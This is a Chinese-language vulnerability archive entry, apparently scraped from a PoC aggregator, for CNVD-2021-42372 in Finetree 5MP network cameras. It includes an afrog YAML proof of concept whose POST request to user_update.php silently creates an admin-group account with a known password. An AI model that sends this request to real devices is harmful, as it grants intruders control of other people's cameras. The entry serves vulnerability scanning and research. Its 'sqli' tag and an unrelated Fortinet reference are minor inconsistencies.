---
title: 'CNVD-2021-42372: Finetree 5MP 摄像机 user_pop.php 任意用户添加漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Finetree 5MP摄像机
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-42372.yaml
biupoc_url: https://poc.biu.life/ti/6OGknFR0pglemX8XEvCVWnFlanf-Geo1HGitI48JtvazfyLgfV1fdD5TSa53P5O862jOXrHfuqetO8_CRtkU2X074eWfId9iWlnk5NQJac5Pmx_uOH2dzQ5A18whK0zCRYkYeqzEVqE
references:
- https://github.com/hktalent/MyDocs/blob/main/Finetree%205MP%20%E6%91%84%E5%83%8F%E6%9C%BA%20user_pop.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E%20CNVD-2021-42372.md
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/Finetree%205MP%20%E6%91%84%E5%83%8F%E6%9C%BA%20user_pop.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E%20CNVD-2021-42372.md
- https://cve.imfht.com/poc_detail/973a3ff80ad0b9d3b5b4aedbf1840f8661fea35b
- http://cn-sec.com/archives/tag/cnvd-2021-42372
- https://www.ddosi.org/iot-vulnerability-wiki/
- https://mrwq.github.io/vulnerability-wiki/
- https://peiqi.wgpsec.org/wiki/iot/Fortinet/Fortinet%20FortiOS%20admin%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CVE-2022-40684.html
- https://github.com/0day404/vulnerability-poc
---

# CNVD-2021-42372: Finetree 5MP 摄像机 user_pop.php 任意用户添加漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6OGknFR0pglemX8XEvCVWnFlanf-Geo1HGitI48JtvazfyLgfV1fdD5TSa53P5O862jOXrHfuqetO8_CRtkU2X074eWfId9iWlnk5NQJac5Pmx_uOH2dzQ5A18whK0zCRYkYeqzEVqE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Finetree 5MP摄像机
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Finetree 5MP 摄像机 user_pop.php文件存在未授权任意用户添加，攻击者添加后可以获取后台权限p="Finetree-5MP-Network-Camera"

## PoC

```yaml
id: CNVD-2021-42372

info:
  name: Finetree 5MP 摄像机 user_pop.php 任意用户添加漏洞
  author: zan8in
  severity: high
  description: |-
    Finetree 5MP 摄像机 user_pop.php文件存在未授权任意用户添加，攻击者添加后可以获取后台权限
    p="Finetree-5MP-Network-Camera"
  reference:
    - https://www.cnvd.org.cn/patchInfo/show/270651
  tags: cnvd,cnvd2021,sqli
  created: 2021/10/23

rules:
  r0:
    request:
      method: GET
      path: /quicksetup/user_pop.php?method=add
    expression: response.status == 200 && response.body.bcontains(b'name="user_name_field"') && response.body.bcontains(b'name="password_field"') && response.body.bcontains(b'name="confirm_password_field"')
  r1:
    request:
      method: POST
      path: /quicksetup/user_update.php
      body: "method=add&user=admin1234&pwd=admin1234&group=2&ptz_enable=0"
    expression: response.status == 200 && response.headers["server"].contains("WintenDo") && (response.body.bcontains(b'200') || response.body.bcontains(b'804'))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_cnvd-2021-42372-finetree-5mp-摄像机-user-pop-php-任意用户添加漏洞.yaml`](../../pocs/2025/2025_cnvd-2021-42372-finetree-5mp-摄像机-user-pop-php-任意用户添加漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-42372.yaml
- https://github.com/hktalent/MyDocs/blob/main/Finetree%205MP%20%E6%91%84%E5%83%8F%E6%9C%BA%20user_pop.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E%20CNVD-2021-42372.md
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/Finetree%205MP%20%E6%91%84%E5%83%8F%E6%9C%BA%20user_pop.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E%20CNVD-2021-42372.md
- https://cve.imfht.com/poc_detail/973a3ff80ad0b9d3b5b4aedbf1840f8661fea35b
- http://cn-sec.com/archives/tag/cnvd-2021-42372
- https://www.ddosi.org/iot-vulnerability-wiki/
- https://mrwq.github.io/vulnerability-wiki/
- https://peiqi.wgpsec.org/wiki/iot/Fortinet/Fortinet%20FortiOS%20admin%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%20CVE-2022-40684.html
- https://github.com/0day404/vulnerability-poc
